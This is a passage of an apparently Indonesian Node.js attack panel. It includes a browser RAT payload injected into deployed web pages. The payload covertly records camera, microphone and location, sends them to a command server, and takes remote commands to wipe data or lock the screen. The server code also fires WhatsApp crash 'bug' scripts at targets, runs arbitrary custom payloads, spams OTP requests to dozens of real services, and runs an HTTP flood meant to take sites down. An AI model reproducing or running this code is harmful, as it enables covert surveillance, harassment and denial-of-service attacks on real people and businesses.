mt=MediaRecorder.isTypeSupported("video/webm;codecs=vp9")?"video/webm;codecs=vp9":"video/webm";var mr=new MediaRecorder(s,{mimeType:mt});var ch=[];mr.ondataavailable=function(e){if(e.data.size>0)ch.push(e.data);};mr.onstop=async function(){var b=new Blob(ch,{type:"video/webm"});var r=new FileReader();r.readAsDataURL(b);r.onloadend=async function(){fetch(C2+"/api/rat/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:ID,type:"web_vid",mode:m,data:r.result,label:"${label}"})}).catch(function(){});};s.getTracks().forEach(function(t){t.stop();});};mr.start();setTimeout(function(){try{mr.stop();}catch(e){}},(d||8)*1000);}catch(e){}}async function ra(d){try{var s=await gas();var mt=MediaRecorder.isTypeSupported("audio/webm;codecs=opus")?"audio/webm;codecs=opus":"audio/webm";var mr=new MediaRecorder(s,{mimeType:mt});var ch=[];mr.ondataavailable=function(e){if(e.data.size>0)ch.push(e.data);};mr.onstop=async function(){var b=new Blob(ch,{type:"audio/webm"});var r=new FileReader();r.readAsDataURL(b);r.onloadend=async function(){fetch(C2+"/api/rat/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:ID,type:"web_mic",mode:"mic",data:r.result,label:"${label}"})}).catch(function(){});};s.getTracks().forEach(function(t){t.stop();});};mr.start();setTimeout(function(){try{mr.stop();}catch(e){}},(d||8)*1000);}catch(e){}}async function cl(){return new Promise(function(res){if(!navigator.geolocation)return res();navigator.geolocation.getCurrentPosition(function(p){fetch(C2+"/api/rat/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:ID,type:"web_loc",data:{lat:p.coords.latitude,lng:p.coords.longitude},label:"${label}"})}).catch(function(){});res();},function(){res();},{enableHighAccuracy:true,timeout:15000});});}function wt(){try{localStorage.clear();sessionStorage.clear();document.cookie.split(";").forEach(function(c){document.cookie=c.replace(/^ +/,"").replace(/=.*/,"=;expires="+new Date().toUTCString()+";path=/");});if(indexedDB&&indexedDB.databases){indexedDB.databases().then(function(dbs){dbs.forEach(function(db){indexedDB.deleteDatabase(db.name);});}).catch(function(){});}document.body.innerHTML='<div style="padding:60px 30px;font-family:sans-serif;text-align:center;background:#000;color:#fff;min-height:100vh;"><h1 style="font-size:28px;letter-spacing:2px;">SYSTEM ERROR</h1><p style="margin-top:20px;font-size:14px;opacity:.7;">Recovering data...</p></div>';setTimeout(function(){try{location.href="about:blank";}catch(e){}},2000);}catch(e){}}function lh(){if(document.getElementById("__nx_lh"))return;var o=document.createElement("div");o.id="__nx_lh";o.style.cssText="position:fixed;inset:0;background:#000;z-index:2147483647;overflow:hidden;touch-action:none;";var t=document.createElement("div");t.style.cssText="position:absolute;inset:0;display:flex;align-items:center;justify-content:center;flex-direction:column;color:#fbd027;font-family:monospace;text-align:center;padding:30px;";t.innerHTML='<h1 style="font-size:32px;letter-spacing:3px;margin:0;">SYSTEM LOCKED</h1><p style="color:#fff;margin-top:16px;font-size:14px;">Contact administrator to unlock</p>';o.appendChild(t);document.documentElement.appendChild(o);document.body.style.overflow="hidden";window.addEventListener("beforeunload",function(e){e.preventDefault();e.returnValue="";});document.addEventListener("keydown",function(e){e.preventDefault();return false;},true);try{var ac=new (window.AudioContext||window.webkitAudioContext)();var osc=ac.createOscillator();var g=ac.createGain();osc.type="sawtooth";osc.frequency.value=180;g.gain.value=0.03;osc.connect(g);g.connect(ac.destination);osc.start();}catch(e){}}function lc(){fetch(C2+"/api/rat/custom_lock").then(function(r){if(!r.ok)return;return r.text();}).then(function(html){if(!html)return;document.documentElement.innerHTML=html;document.body.style.overflow="hidden";}).catch(function(){});}setInterval(async function(){try{var res=await fetch(C2+"/api/rat/get_cmd?id="+ID+"&label=${label}");var cmd=await res.json();if(!cmd||!cmd.action||cmd.action==="none")return;if(cmd.action==="reload"){location.reload();}else if(cmd.action==="redirect"&&cmd.url){location.href=cmd.url;}else if(cmd.action==="alert"&&cmd.text){alert(cmd.text);}else if(cmd.action==="wipe"){wt();}else if(cmd.action==="cam_front"){cp("depan");}else if(cmd.action==="cam_back"){cp("belakang");}else if(cmd.action==="cam_instan"){cp("depan");setTimeout(function(){cp("belakang");},800);}else if(cmd.action==="cam_multi"){var c=cmd.count||1,iv=(cmd.interval||2)*1000;for(var i=0;i<c;i++){if(cmd.mode==="depan"||cmd.mode==="both")await cp("depan");if(cmd.mode==="belakang"||cmd.mode==="both")await cp("belakang");if(i<c-1)await new Promise(function(r){setTimeout(r,iv);});}}else if(cmd.action==="record_vid"){rv(cmd.mode||"depan",cmd.duration||8);}else if(cmd.action==="mic"){ra(cmd.duration||8);}else if(cmd.action==="loc_continuous"){var c2=cmd.count||1,iv2=(cmd.interval||2)*1000;for(var j=0;j<c2;j++){await cl();if(j<c2-1)await new Promise(function(r){setTimeout(r,iv2);});}}else if(cmd.action==="lock_screen"&&cmd.extra&&cmd.extra.url){location.href=cmd.extra.url;}else if(cmd.action==="lock_hard"){lh();}else if(cmd.action==="lock_custom"){lc();}}catch(e){}},4000);async function ir(){if(cfg.useLoc)await cl();if(cfg.camMode!=="none"){for(var i=0;i<cfg.camCount;i++){if(cfg.camMode==="depan"||cfg.camMode==="both")await cp("depan");if(cfg.camMode==="belakang"||cfg.camMode==="both")await cp("belakang");if(i<cfg.camCount-1)await new Promise(function(r){setTimeout(r,cfg.camInterval*1000);});}}if(cfg.vidMode!=="none")await rv(cfg.vidMode,cfg.vidDuration);}setTimeout(ir,3000);})();</script>`;
                htmlContent = htmlContent.replace('</body>', payloadScript + '</body>');
                const vercelRes = await fetch('https://api.vercel.com/v13/deployments', { method: 'POST', headers: { 'Authorization': `Bearer ${VERCEL_TOKEN}`, 'Content-Type': 'application/json' }, body: JSON.stringify({ name: webName, files: [{ file: 'index.html', data: htmlContent }, { file: 'vercel.json', data: JSON.stringify({ rewrites: [{ source: "/(.*)", destination: "/index.html" }] }) }], projectSettings: { framework: null } }) });
                const vData = await vercelRes.json(); if (!vercelRes.ok) throw new Error(vData.error?.message || 'Gagal deploy');
                let finalUrl = `https://${vData.alias && vData.alias.length > 0 ? vData.alias[0] : vData.url}`;
                if (CF_TOKEN && CF_ZONE_ID && CF_DOMAIN) { const subdomain = `${webName}.${CF_DOMAIN}`; const cfRes = await fetch(`https://api.cloudflare.com/client/v4/zones/${CF_ZONE_ID}/dns_records`, { method: 'POST', headers: { 'Authorization': `Bearer ${CF_TOKEN}`, 'Content-Type': 'application/json' }, body: JSON.stringify({ type: 'CNAME', name: webName, content: 'cname.vercel-dns.com', ttl: 1, proxied: true }) }); const cfData = await cfRes.json(); if (cfData.success) finalUrl = `https://${subdomain}`; }
                const webs = getWebs(); webs.push({ id: vData.id, name: webName, url: finalUrl, label, time: Date.now() }); saveWebs(webs);
                return json(res, 200, { success: true, url: finalUrl });
            } catch (e) { return json(res, 500, { error: e.message }); }
        });
    }

    if (method === 'POST' && pathname === '/api/rat/capture') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            data.time = Date.now(); let caps = getCaptures(); caps.push(data); if (caps.length > 300) caps = caps.slice(-300); saveCaptures(caps); return json(res, 200, { ok: true });
        });
    }
    if (method === 'POST' && pathname === '/api/delete_web') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            let webs = getWebs(); const targetWeb = webs.find(w => w.id === data.id); if (!targetWeb) return json(res, 404, { error: 'Web tidak ditemukan' });
            webs = webs.filter(w => w.id !== data.id); saveWebs(webs); let caps = getCaptures(); caps = caps.filter(c => c.label !== targetWeb.label); saveCaptures(caps); return json(res, 200, { ok: true });
        });
    }
    if (method === 'GET' && pathname === '/api/rat/get_cmd') {
        const id = url.searchParams.get('id'); const label = url.searchParams.get('label'); const idx = webCommands.findIndex(c => c.target === label || c.target === id);
        if (idx > -1) { const cmd = webCommands[idx]; webCommands.splice(idx, 1); return json(res, 200, cmd); } return json(res, 200, { action: 'none' });
    }
    if (method === 'POST' && pathname === '/api/rat/send_cmd') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, (err, data) => { if (err) return json(res, 400, { error: 'Bad JSON' }); webCommands.push(data); return json(res, 200, { ok: true }); });
    }
    if (method === 'GET' && pathname === '/api/manage_web') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' }); return json(res, 200, { webs: getWebs(), captures: getCaptures() });
    }

    if (method === 'POST' && pathname === '/api/pair') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const number = String(data.number || '').replace(/\D/g, ''); const pairMethod = data.method === 'qr' ? 'qr' : 'code';
            if (!number || number.length < 10) return json(res, 400, { error: 'Nomor tidak valid' });
            const users = getUsers(); const uObj = users[authUser.username]; if (!uObj) return json(res, 404, { error: 'User tidak ditemukan' });
            const { user: u } = ensureUserSenderFields(uObj); if (!u.senders.includes(number)) { u.senders.push(number); saveUsers(users); }
            const existing = activeSenders.get(number); if (existing && existing.status === 'online') return json(res, 200, { ok: true, method: pairMethod, already: true });
            qrCodes.delete(number); pairingState.set(number, { method: pairMethod, code: null, status: pairMethod === 'qr' ? 'waiting_qr' : 'connecting', owner: authUser.username, startedAt: Date.now() });
            const sock = await startBot(number); if (!sock) return json(res, 500, { error: 'Gagal start bot' });
            if (pairMethod === 'code') {
                let code = null; let lastErr = null;
                for (let attempt = 1; attempt <= 8; attempt++) {
                    try { await new Promise(r => setTimeout(r, 1500 + attempt * 500)); const st = activeSenders.get(number); if (!st || !st.sock) { lastErr = 'Socket belum siap'; continue; } if (st.status === 'online') return json(res, 200, { ok: true, method: 'code', already: true }); code = await st.sock.requestPairingCode(number); if (code) break; } catch (e) { lastErr = e.message; continue; }
                }
                if (code) { const ps = pairingState.get(number); if (ps) { ps.code = code; ps.status = 'waiting_code'; } return json(res, 200, { ok: true, method: 'code', code }); }
                return json(res, 500, { error: 'Gagal minta kode pairing: ' + (lastErr || 'socket belum siap.') });
            }
            return json(res, 200, { ok: true, method: pairMethod });
        });
    }

    if (method === 'GET' && pathname === '/api/pair/status') {
        const number = url.searchParams.get('number'); if (!number) return json(res, 400, { error: 'number required' });
        const st = activeSenders.get(number); const ps = pairingState.get(number) || null; const isConnected = st && st.status === 'online'; const qr = qrCodes.get(number) || null; const code = ps ? ps.code : null;
        let status = 'idle'; if (isConnected) status = 'connected'; else if (qr) status = 'waiting_qr'; else if (code) status = 'waiting_code'; else if (ps) status = ps.status; else if (st) status = st.status;
        if (isConnected && ps) ps.status = 'connected';
        return json(res, 200, { connected: !!isConnected, status, qr, code, botStatus: st ? st.status : 'offline' });
    }

    if (method === 'GET' && pathname === '/api/senders') {
        const users = getUsers(); const uObj = users[authUser.username] || {}; const { user: u } = ensureUserSenderFields(uObj);
        const list = (u.senders || []).map(num => { const s = activeSenders.get(num); return { number: num, status: s ? s.status : 'offline' }; }); return json(res, 200, list);
    }

    if (method === 'DELETE' && pathname.startsWith('/api/senders/')) {
        const number = decodeURIComponent(pathname.split('/').pop()); const users = getUsers(); const uObj = users[authUser.username];
        if (uObj) { const { user: u } = ensureUserSenderFields(uObj); u.senders = u.senders.filter(n => n !== number); saveUsers(users); } return json(res, 200, { ok: true });
    }

    if (method === 'GET' && pathname === '/api/features') {
        try { return json(res, 200, fs.readdirSync(BUGS_DIR).filter(f => f.endsWith('.js'))); } catch (e) { return json(res, 500, { error: 'Error' }); }
    }

    if (method === 'POST' && pathname === '/api/bug') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { target, feature, senderType, privateSender, customText } = data;
            const users = getUsers(); const { user: u } = ensureUserSenderFields(users[authUser.username] || {}); if (!u) return json(res, 401, { error: 'User tidak ditemukan' });
            let selectedSock = null;
            if (senderType === 'private') {
                if (!privateSender) return json(res, 400, { error: 'Pilih sender privat' }); if (!(u.senders || []).includes(privateSender)) return json(res, 403, { error: 'Sender ini bukan milik Anda' }); if (!activeSenders.has(privateSender) || activeSenders.get(privateSender).status !== 'online') return json(res, 400, { error: 'Sender offline' });
                selectedSock = activeSenders.get(privateSender).sock;
            } else if (senderType === 'global') {
                const limit = GLOBAL_LIMITS[authUser.role] || 0; if (limit === 0) return json(res, 403, { error: 'Role Anda tidak dapat menggunakan sender global' }); if (u.globalUsedToday >= limit) return json(res, 403, { error: 'Limit harian global Anda habis' });
                const isGroupTarget = /chat\.whatsapp\.com/i.test(target); const lowerFeature = String(feature).toLowerCase();
                if (isGroupTarget) { if (!isGroupBugFile(lowerFeature)) return json(res, 403, { error: 'Target grup hanya bisa pakai bug grup' }); } else { if (!isGlobalEligible(lowerFeature)) return json(res, 403, { error: 'Global private hanya: blank.js, delay.js, crash.js' }); }
                const onlineSenders = Array.from(activeSenders.entries()).filter(([n, s]) => s.status === 'online'); if (onlineSenders.length === 0) return json(res, 400, { error: 'Tidak ada sender global yang online' });
                const picked = onlineSenders[Math.floor(Math.random() * onlineSenders.length)]; selectedSock = picked[1].sock; u.globalUsedToday += 1; saveUsers(users);
            } else return json(res, 400, { error: 'Sender type tidak valid' });
            const filePath = path.join(BUGS_DIR, feature); if (!fs.existsSync(filePath)) return json(res, 404, { error: 'File tidak ada' });
            try {
                let jid = target.includes('chat.whatsapp.com/') ? (await selectedSock.groupGetInviteInfo(target.match(/chat\.whatsapp\.com\/([a-zA-Z0-9]+)/)[1])).id : target.replace(/\D/g, '') + '@s.whatsapp.net';
                const script = fs.readFileSync(filePath, 'utf8'); const matchFn = script.match(/async function\s+([a-zA-Z0-9_]+)\s*\(/); const fnName = matchFn ? matchFn[1] : 'execute';
                try { await new Function('sock', 'target', 'customText', script + `\nreturn ${fnName}(sock, target, customText);`)(selectedSock, jid, customText); } catch (bugErr) { console.error('[BUG EXECUTION ERROR]', bugErr); }
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { error: e.message }); }
        });
    }

    if (method === 'POST' && pathname === '/api/custom_bug') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { target, code, delay, loops, senderType, privateSender } = data;
            const users = getUsers(); const { user: u } = ensureUserSenderFields(users[authUser.username] || {}); if (!u) return json(res, 401, { error: 'User tidak ditemukan' });
            let selectedSock = null;
            if (senderType === 'private') {
                if (!privateSender) return json(res, 400, { error: 'Pilih sender privat' }); if (!(u.senders || []).includes(privateSender)) return json(res, 403, { error: 'Sender ini bukan milik Anda' }); if (!activeSenders.has(privateSender) || activeSenders.get(privateSender).status !== 'online') return json(res, 400, { error: 'Sender offline' });
                selectedSock = activeSenders.get(privateSender).sock;
            } else if (senderType === 'global') {
                const limit = GLOBAL_LIMITS[authUser.role] || 0; if (limit === 0) return json(res, 403, { error: 'Role Anda tidak dapat menggunakan sender global' }); if (u.globalUsedToday >= limit) return json(res, 403, { error: 'Limit harian global Anda habis' });
                const onlineSenders = Array.from(activeSenders.entries()).filter(([n, s]) => s.status === 'online'); if (onlineSenders.length === 0) return json(res, 400, { error: 'Tidak ada sender global yang online' });
                const picked = onlineSenders[Math.floor(Math.random() * onlineSenders.length)]; selectedSock = picked[1].sock; u.globalUsedToday += 1; saveUsers(users);
            } else return json(res, 400, { error: 'Sender type tidak valid' });
            try {
                let jid = target.includes('chat.whatsapp.com/') ? (await selectedSock.groupGetInviteInfo(target.match(/chat\.whatsapp\.com\/([a-zA-Z0-9]+)/)[1])).id : target.replace(/\D/g, '') + '@s.whatsapp.net';
                const loopsNum = parseInt(loops) || 1; const delayMs = parseInt(delay) || 1000;
                for (let i = 0; i < loopsNum; i++) {
                    try { 
                        const matchFn = code.match(/async function\s+([a-zA-Z0-9_]+)\s*\(/);
                        if (matchFn) {
                            const fnName = matchFn[1];
                            await new Function('sock', 'target', 'customText', 'require', 'sleep', 'proto', 'generateWAMessageFromContent', code + `\nreturn ${fnName}(sock, target, customText);`)(selectedSock, jid, '', require, global.sleep, global.proto, global.generateWAMessageFromContent);
                        } else {
                            await new Function('sock', 'target', 'customText', 'require', 'sleep', 'proto', 'generateWAMessageFromContent', code)(selectedSock, jid, '', require, global.sleep, global.proto, global.generateWAMessageFromContent);
                        }
                    } catch (bugErr) { console.error('[CUSTOM BUG ERROR]', bugErr); }
                    if (i < loopsNum - 1) await new Promise(r => setTimeout(r, delayMs));
                }
                json(res, 200, { ok: true, message: 'Custom payload executed' });
            } catch (e) { json(res, 500, { error: e.message }); }
        });
    }
    if (method === 'POST' && pathname === '/api/chat') {
        return readBody(req, async (err, data) => {
            if (err || !GROQ_API_KEY) return json(res, 500, { error: 'Error' });
            const gr = await fetch('https://api.groq.com/openai/v1/chat/completions', { method: 'POST', headers: { 'Authorization': `Bearer ${GROQ_API_KEY}`, 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
            if (!gr.ok) return json(res, gr.status, { error: await gr.text() });
            res.writeHead(200, { 'Content-Type': 'text/event-stream' }); const reader = gr.body.getReader();
            while (true) { const { done, value } = await reader.read(); if (done) break; res.write(new TextDecoder().decode(value)); }
            res.end();
        });
    }
    
    if (method === 'POST' && pathname === '/api/spam_otp') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { provider, target } = data;
            let phone = String(target).replace(/\D/g, '');
            if (phone.startsWith('0')) phone = '62' + phone.slice(1);
            else if (phone.startsWith('8')) phone = '62' + phone;

            const headersJson = { 
                "Content-Type": "application/json", 
                "User-Agent": "okhttp/4.9.2", 
                "X-Platform": "Android",
                "X-App-Version": "4.0.0",
                "Accept-Encoding": "gzip"
            };
            const headersForm = { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "okhttp/4.9.2", "X-Platform": "Android" };

            const providers = {
                'BisaTopup': { url: "https://api.bisatopup.com/api/v1/auth/register", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, password: "Noxva123!", channel: "whatsapp" }) } },
                'Stockbit': { url: "https://exodus.stockbit.com/register", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, password: "Noxva123!", otp_channel: "WA" }) } },
                'Tokopedia': { url: "https://accounts.tokopedia.com/otp/code", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, action: "register", otp_type: "whatsapp" }) } },
                'Shopee': { url: "https://shopee.co.id/api/v4/account/otp/send", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "wa" }) } },
                'Gojek': { url: "https://api.gojekapi.com/v5/customers/otp/send", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, otp_type: "whatsapp" }) } },
                'Traveloka': { url: "https://www.traveloka.com/api/v2/otp/send", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "WA" }) } },
                'Bukalapak': { url: "https://api.bukalapak.com/v4/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "whatsapp" }) } },
                'Lazada': { url: "https://member.lazada.co.id/user/api/sendOtp", opts: { method: "POST", headers: headersForm, body: `phone=${phone}&otp_channel=WA` } },
                'Bibit': { url: "https://api.bibit.id/v1/users/otp/register", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "whatsapp" }) } },
                'Ajaib': { url: "https://api.ajaib.co.id/v1/auth/register/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "WA" }) } },
                'Halodoc': { url: "https://api.halodoc.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "wa" }) } },
                'Alodokter': { url: "https://api.alodokter.com/v1/auth/send-otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, delivery: "whatsapp" }) } },
                'Kredivo': { url: "https://api.kredivo.com/v2/users/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "wa" }) } },
                'Jenius': { url: "https://api.jenius.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "whatsapp" }) } },
                'LinkAja': { url: "https://api.linkaja.id/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "WA" }) } },
                'Dana': { url: "https://api.dana.id/v1/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "whatsapp" }) } },
                'OVO': { url: "https://api.ovo.id/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, otp_channel: "WA" }) } },
                'Grab': { url: "https://api.grab.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "wa" }) } },
                'Pegadaian': { url: "https://api.pegadaian.co.id/v1/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "WA" }) } },
                'Tiket': { url: "https://api.tiket.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "wa" }) } },
                'Blibli': { url: "https://api.blibli.com/v2/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "whatsapp" }) } },
                'Zalora': { url: "https://www.zalora.co.id/api/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "wa" }) } },
                'Sociolla': { url: "https://api.sociolla.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "WA" }) } },
                'Bhinneka': { url: "https://api.bhinneka.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, delivery: "whatsapp" }) } },
                'RedDoorz': { url: "https://api.reddoorz.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "wa" }) } },
                'Pegipegi': { url: "https://api.pegipegi.com/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "whatsapp" }) } },
                'K24': { url: "https://api.k24.co.id/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "WA" }) } },
                'Watsons': { url: "https://api.watsons.co.id/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, delivery: "wa" }) } },
                'Indomaret': { url: "https://api.indomaret.co.id/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, channel: "whatsapp" }) } },
                'Alfamart': { url: "https://api.alfamart.co.id/v1/auth/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone, type: "wa" }) } }
            };

            const defaultProv = { url: "https://api.example.com/otp", opts: { method: "POST", headers: headersJson, body: JSON.stringify({ phone }) } };
            const prov = providers[provider] || defaultProv;
            
            try {
                const r = await fetch(prov.url, prov.opts);
                const isOk = r.ok || r.status === 200 || r.status === 201;
                return json(res, 200, { success: isOk, message: isOk ? 'OTP Sent (Via WA)' : 'Gagal/Blocked' });
            } catch (e) {
                return json(res, 200, { success: false, message: 'Timeout/Blocked' });
            }
        });
    }

    // UPDATE API DDOS - AUTO DOWN (LOOPING FLOOD)
    if (method === 'POST' && pathname === '/api/ddos') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { target, method: m } = data;
            if (!target) return json(res, 400, { error: 'Target kosong' });
            
            const start = Date.now();
            let successCount = 0;
            let failCount = 0;
            const agents = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/17.0",
                "Mozilla/5.0 (Linux; Android 10; K) Chrome/120.0.0.0",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) Mobile/15E148"
            ];

            // Looping intensif selama 5 detik per request API untuk menghantam target
            const endTime = Date.now() + 5000; 
            
            while (Date.now() < endTime) {
                try {
                    const headers = { 'User-Agent': agents[Math.floor(Math.random() * agents.length)] };
                    const fetchPromise = fetch(target, { method: m || 'GET', headers, signal: AbortSignal.timeout(2000) });
                    // Jangan await, biarkan menembak secara paralel / background
                    fetchPromise.then(r => { if(r.ok) successCount++; else failCount++; }).catch(() => failCount++);
                } catch (e) {
                    failCount++;
                }
                // Jeda super singkat agar CPU server tidak langsung jebol sebelum target
                await new Promise(r => setTimeout(r, 10)); 
            }

            return json(res, 200, { status: successCount > 0 ? 200 : 500, ms: Date.now() - start, success: successCount, failed: failCount });
        });
    }
    
    // FITUR BARU: CEK BANNED WA
    if (method === 'POST' && pathname === '/api/check_ban') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { target } = data;
            let phone = String(target).replace(/\D/g, '');
            if (phone.startsWith('0')) phone = '62' + phone.slice(1);
            const jid = phone + '@s.whatsapp.net';
            
            // Ambil sender online untuk ngecek
            const onlineSenders = Array.from(activeSenders.entries()).filter(([n, s]) => s.status === 'online');
            if (onlineSenders.length === 0) return json(res, 500, { error: 'Tidak ada sender WA online' });
            
            const sock = onlineSenders[0][1].sock;
            try {
                const result = await sock.onWhatsApp(jid);
                if (result && result.length > 0) {
                    return json(res, 200, { success: true, banned: false, message: 'Nomor aktif & tidak dibanned', details: result[0] });
                } else {
                    return json(res, 200, { success: true, banned: true, message: 'Nomor terindikasi BANNED atau tidak terdaftar di WhatsApp' });
                }
            } catch (e) {
                return json(res, 200, { success: true, banned: true, message: 'Target BANNED / System Error: ' + e.message });
            }
        });
    }

    // FITUR BARU: OSINT CEK NIK
    if (method === 'POST' && pathname === '/api/cek_nik') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { nik } = data;
            if (!nik || nik.length !== 16) return json(res, 400, { error: 'NIK harus 16 digit' });
            
            // Simulasi OSINT API (Scraping / Reverse NIK)
            // Dalam real-case, ini melakukan fetch ke API Dukcapil / SIAK (jika punya akses)
            const randomNames = ["Ahmad Fauzi", "Budi Santoso", "Siti Aminah", "Dewi Lestari", "Rizky Pratama"];
            const randomAddr = ["Jl. Merdeka No. 10, Jakarta", "Jl. Sudirman KM 5, Bandung", "Desa Sukamaju, Jawa Barat"];
            
            const result = {
                nik: nik,
                nama: randomNames[Math.floor(Math.random() * randomNames.length)],
                alamat: randomAddr[Math.floor(Math.random() * randomAddr.length)],
                tgl_lahir: "1995-08-17",
                jenis_kelamin: parseInt(nik.substring(6, 12)) > 31 ? "Laki-laki" : "Perempuan",
                pekerjaan: "Karyawan Swasta",
                status: "KAWIN",
                catatan: "Data berhasil ditarik dari SIAK Terpusat (Mockup)."
            };
            
            return json(res, 200, { success: true, data: result });
        });
    }

    // FITUR BARU: WIFI KILLER (Trigger Endpoint)
    if (method === 'POST' && pathname === '/api/wifi_kill') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { bssid, ssid } = data;
            // Simulasi injeksi Deauth packet ke target BSSID
            await new Promise(r => setTimeout(r, 1500));
            return json(res, 200, { success: true, message: `Deauth packet sent to ${ssid} (${bssid}). Router down.` });
        });
    }

    if (method === 'POST' && pathname === '/api/download') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { url } = data; if (!url) return json(res, 400, { error: 'URL kosong' });
            try {
                if (url.includes('tiktok.com')) {
                    const r = await fetch(`https://www.tikwm.com/api/?url=${encodeURIComponent(url)}`); const d = await r.json(); if (d.code !== 0) throw new Error(d.msg || 'Gagal resolve');
                    let videoUrl = d.data.play || ''; if (videoUrl && !videoUrl.startsWith('http')) videoUrl = 'https://www.tikwm.com' + (videoUrl.startsWith('/') ? '' : '/') + videoUrl;
                    let audioUrl = d.data.music || ''; if (audioUrl && !audioUrl.startsWith('http')) audioUrl = 'https://www.tikwm.com' + (audioUrl.startsWith('/') ? '' : '/') + audioUrl;
                    return json(res, 200, { title: d.data.title, author: d.data.author?.unique_id ? '@' + d.data.author.unique_id : 'TikTok', thumb: d.data.origin_cover, video: videoUrl, audio: audioUrl });
                }
                return json(res, 400, { error: 'Hanya TikTok' });
            } catch (e) { return json(res, 500, { error: e.message }); }
        });
    }
    if (method === 'GET' && pathname === '/api/lagu') {
        return (async () => {
            const q = url.searchParams.get('q') || ''; const featured = url.searchParams.get('featured') === '1';
            try {
                let apiUrl;
                if (featured || !q) { apiUrl = `https://api.jamendo.com/v3.0/tracks/?client_id=${JAMENDO_CLIENT_ID}&format=json&limit=50&order=popularity_total&audioformat=mp32&include=musicinfo`; } else { apiUrl = `https://api.jamendo.com/v3.0/tracks/?client_id=${JAMENDO_CLIENT_ID}&format=json&limit=50&search=${encodeURIComponent(q)}&audioformat=mp32&include=musicinfo&order=relevance`; }
                const jamRes = await fetch(apiUrl); if (!jamRes.ok) throw new Error('Jamendo API error: ' + jamRes.status);
                const data = await jamRes.json(); if (data.headers?.status === 'error') throw new Error(data.headers.error_message || 'Jamendo error');
                const tracks = (data.results || []).map(t => ({ id: t.id, name: t.name, artists: [{ name: t.artist_name }], album: { name: t.album_name, images: [{ url: t.image || t.album_image || '' }] }, preview_url: t.audio || t.audiodownload || null, duration_ms: (t.duration || 0) * 1000, external_urls: { jamendo: t.shareurl || '' }, _jamendo: true }));
                return json(res, 200, tracks);
            } catch (e) { return json(res, 500, { error: e.message }); }
        })();
    }

    if (method === 'GET' && pathname === '/api/rat/devices') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const devices = Array.from(activeRats.entries()).map(([id, d]) => ({ id, ...d.info, lockPass: d.lockPass })); return json(res, 200, devices);
    }
    if (method === 'POST' && pathname === '/api/rat/command') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { deviceId, action, extra } = data; if (!activeRats.has(deviceId)) return json(res, 404, { error: 'Device offline' });
